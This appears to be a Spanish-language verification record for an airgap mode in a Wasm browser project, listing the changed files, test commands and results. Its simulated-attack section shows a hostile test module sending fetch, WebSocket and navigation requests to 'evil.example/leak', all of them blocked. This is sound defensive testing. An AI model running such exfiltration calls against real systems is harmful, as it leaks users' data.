# Evidencia AIR01 — Modo Estanco (anti-exfiltración por pestaña/sesión)

## Propiedad comprobada

Se añade un **switch de Modo Estanco (`ESTANCO` / `RED OK`, atajo `Ctrl+E`)** visible en la barra confiable (`chrome`) en el extremo derecho de la fila de la barra de direcciones, controlado exclusivamente por el host por `SessionId`/pestaña:

- **Revocación inmediata y fail-closed:** activar Modo Estanco (`Host::set_session_airgap(session, true)` o `toggle_session_airgap`) inserta la sesión en `airgap_sessions`, llama a `close_session` en `net` y `https` (revocando grants, cancelando `fetch` en vuelo y cerrando canales `ws` activos) y descarta cualquier confirmación de navegación externa pendiente (`pending_confirm`). Desactivar el switch **no** restaura los permisos previamente revocados.
- **Bloqueo total en el host:** con Modo Estanco activo, `HostFetchBridge` y `HostWsBridge` devuelven `BlockedDestination` (código `-5` en `wasos_v0`), `Host::{allow_net_destination, net_fetch, start_dynamic_fetch, poll_dynamic_fetch, open_dynamic_ws, send_dynamic_ws, recv_dynamic_ws}` devuelven `BlockedDestination`, `Host::https_download` devuelve `Unavailable`, `Host::load_wasm_inner` y `Host::evaluate_nav_request_for_session` devuelven `ForbiddenDestination`, `Host::auto_mount_manifest`/`mount_manifest_bytes` devuelven `Unavailable`, `Host::step_abi_app`/`step_interactive_session_with_events` descartan `report.nav_request` incluso con gesto real de usuario (`MouseDown`), y `desktop/loader.rs::load_url_into_tab` corta antes de `resolve_target` (evitando consultas DNS).
- **Trabajo local offline preservado:** `Host::load_local_wasm` y los archivos locales elegidos vía selector (`fs_pick_open` + `fs_read` + `surface_present`) siguen funcionando con cero paquetes salientes.
- **Respaldo de kernel:** en Linux, `wasos-abi-child` sigue ejecutándose dentro de su propio namespace de red vacío (`CLONE_NEWNET`), verificado comparando `/proc/<pid>/ns/net` frente a `/proc/self/ns/net`.
- **Aislamiento por pestaña:** activar Modo Estanco en una pestaña no afecta a las pestañas vecinas.
- **Huella en RAM:** `Host` solo añade un `BTreeSet<u64>` vacío por defecto (~24 bytes + 8 bytes por pestaña estanca activa), y el botón se pinta sobre el mismo buffer RGBA de la barra confiable existente.

## Archivos tocados

- Contratos (`wasos-protocol`, 0 deps, 0 `unsafe`):
  - `crates/wasos-protocol/src/net.rs` (`EgressMode::Standard` / `Airgap`)
  - `crates/wasos-protocol/src/display.rs` (`DisplayEvent::ToggleAirgap`, `ChromeBarState::airgap`)
  - `crates/wasos-protocol/tests/abi.rs`, `crates/wasos-protocol/tests/display.rs`
- Barra confiable (`wasos-display`):
  - `crates/wasos-display/src/layout.rs` (`CHROME_AIRGAP_WIDTH`, `ChromeHit::Airgap`, `airgap_button_x`, `SCANCODE_E` + `Ctrl` -> `ToggleAirgap`, hit-test en la fila de direcciones)
  - `crates/wasos-display/src/lib.rs` (re-exports)
  - `crates/wasos-display/src/chrome_rgba.rs`, `crates/wasos-display/src/sdl.rs` (render del botón `ESTANCO` / `RED OK` en extremo derecho de la fila de direcciones, ajuste de `addr_w` y `badge`)
  - `crates/wasos-display/tests/display.rs` (`display_airgap_switch_chrome` + literales `ChromeBarState`)
- Host, escritorio y pruebas (`wasos-app`):
  - `crates/wasos-app/src/host/mod.rs` (`airgap_sessions`, limpieza en `close` y `shutdown`)
  - `crates/wasos-app/src/host/net.rs` (`set_session_airgap`, `toggle_session_airgap`, `is_session_airgap`, `session_egress_mode`, bloqueo en puentes y APIs)
  - `crates/wasos-app/src/host/https.rs` (bloqueo en `https_download`)
  - `crates/wasos-app/src/host/browser.rs` (bloqueo en `load_wasm_inner`, `auto_mount_manifest`, `mount_manifest_bytes`, nuevo `evaluate_nav_request_for_session`)
  - `crates/wasos-app/src/host/abi.rs` (propagación de `airgap` a `HostFetchBridge`/`HostWsBridge` y descarte de `nav_request`)
  - `crates/wasos-app/src/desktop/mod.rs` (manejo de `DisplayEvent::ToggleAirgap`, etiqueta `[ESTANCO]`, `bar.airgap`, `gpu_frame_key` con `(bar.airgap, pending_confirm.is_some())`, llamada a `evaluate_nav_request_for_session`)
  - `crates/wasos-app/src/desktop/loader.rs` (corte previo a `resolve_target` en `load_url_into_tab`)
  - `crates/wasos-app/tests/net.rs` (`airgap_local_file_offline_work`, `airgap_exfiltration_attack`)
  - `crates/wasos-app/tests/gpu.rs`, `crates/wasos-app/tests/gpu_window.rs`, `crates/wasos-app/tests/streaming.rs` (literales `ChromeBarState`)
- Documentación y mapa:
  - `SECURITY.md`, `ROADMAP_CHECKLIST.md`, `docs/evidence/AIR01.md`

## Entorno

- Destino de compilación y pruebas: **`./dev --remote`** (Debian 13 `x86_64` Xeon).
- Comprobación de mapa vivo ejecutada localmente con Python 3.

## Comandos exactos y resultados

| Comando | Resultado |
| --- | --- |
| `python3 scripts/gen-ai-context.py && python3 scripts/gen-ai-context.py --check` | `exit 0` (sin deriva ni violaciones de frontera) |
| `./dev --remote case wasos-app airgap_local_file_offline_work --test net --all-features` | `ok` (`0.03s`) |
| `./dev --remote case wasos-app airgap_exfiltration_attack --test net --all-features` | `ok` (`0.04s`) |
| `./dev --remote case wasos-display display_airgap_switch_chrome --test display` | `ok` (`0.00s`) |
| `./dev --remote case wasos-display display --test display` | `15 passed; 0 failed` (`0.01s`) |
| `./dev --remote case wasos-app remove_net --test removal --all-features` | `ok` (`100.39s`) |
| `./dev --remote case wasos-app remove_https --test removal --all-features` | `ok` (`86.30s`) |
| `./dev --remote gate` | `exit 0` (`6m12s`, workspace completo, `wasos-sdk`, `deps-audit`, `fuzz`, 19 retiradas y doc-tests) |

## Incidencias corregidas durante la verificación

1. En el primer `gate` falló `display_address_guard` (`hit_test_chrome(cfg, 640, 2, 600.0, 12.0) == None`) porque el botón `ESTANCO` / `RED OK` se había colocado inicialmente en la fila superior de pestañas (`y = 4..24`). Se movió al extremo derecho de la fila de la barra de direcciones (`y = 26..chrome_height`), manteniendo intactas la fila superior y todas las aserciones existentes.
2. Durante el desarrollo de los tests de `AIR01` se corrigieron la codificación `FileRights::Read = 0`, la ordenación de `queue_picked_file` tras `load_local_wasm`, la firma de `surface_present(ptr, w, h)` y la espera previa de entrada al transporte `fetch` antes de fijar la línea base en `airgap_exfiltration_attack`. También se retiró el bloqueo de `airgap` que se había insertado accidentalmente en `load_local_wasm`.

## Ataque simulado y observación de contención

En `airgap_exfiltration_attack`:
- Con `evil.example:443` concedido previamente, un `fetch` lento en vuelo y un canal `ws` abierto en `victim`, activar Modo Estanco dejó `net_grant_count == Ok(0)`, `fetch_stats().inflight_requests == 0` y `ws_stats().active_channels == 0`.
- Un módulo Wasm hostil en `victim`, con foco real y evento `MouseDown`, ejecutó `input_poll`, `fetch_start("https://evil.example/leak")`, `ws_open("wss://evil.example/leak")` y `nav_request(1, "https://evil.example/leak")`:
  - `fetch_start` devolvió `-5` (`BlockedDestination`, log `F_BLK`).
  - `ws_open` devolvió `-5` (`BlockedDestination`, log `W_BLK`).
  - `report.nav_request` fue `None`.
  - Los contadores de transporte `fetch` y `ws` registraron `0` llamadas nuevas.
- Las APIs directas del host (`allow_net_destination`, `net_fetch` con `SimNetwork` y `connections().is_empty()`, `start_dynamic_fetch`, `open_dynamic_ws`, `https_download`, `navigate_and_load_wasm`, `evaluate_nav_request_for_session`) rechazaron todos los intentos en `victim`.
- La pestaña vecina `neighbor` siguió pudiendo conceder `good.example:443` y completar `net_fetch`.
- Desactivar Modo Estanco (`set_session_airgap(victim, false)`) no restauró el permiso revocado (`net_grant_count(victim) == Ok(0)`).

## Limitaciones y próximo ID habilitado

- Pendiente únicamente si se desea inspección visual manual: pulsar el botón `ESTANCO` / `RED OK` o `Ctrl+E` en la ventana SDL3 local.
- **Próximo ID habilitado en M36:** `SRV01` (servicios locales efímeros en `127.0.0.1` sin Docker).
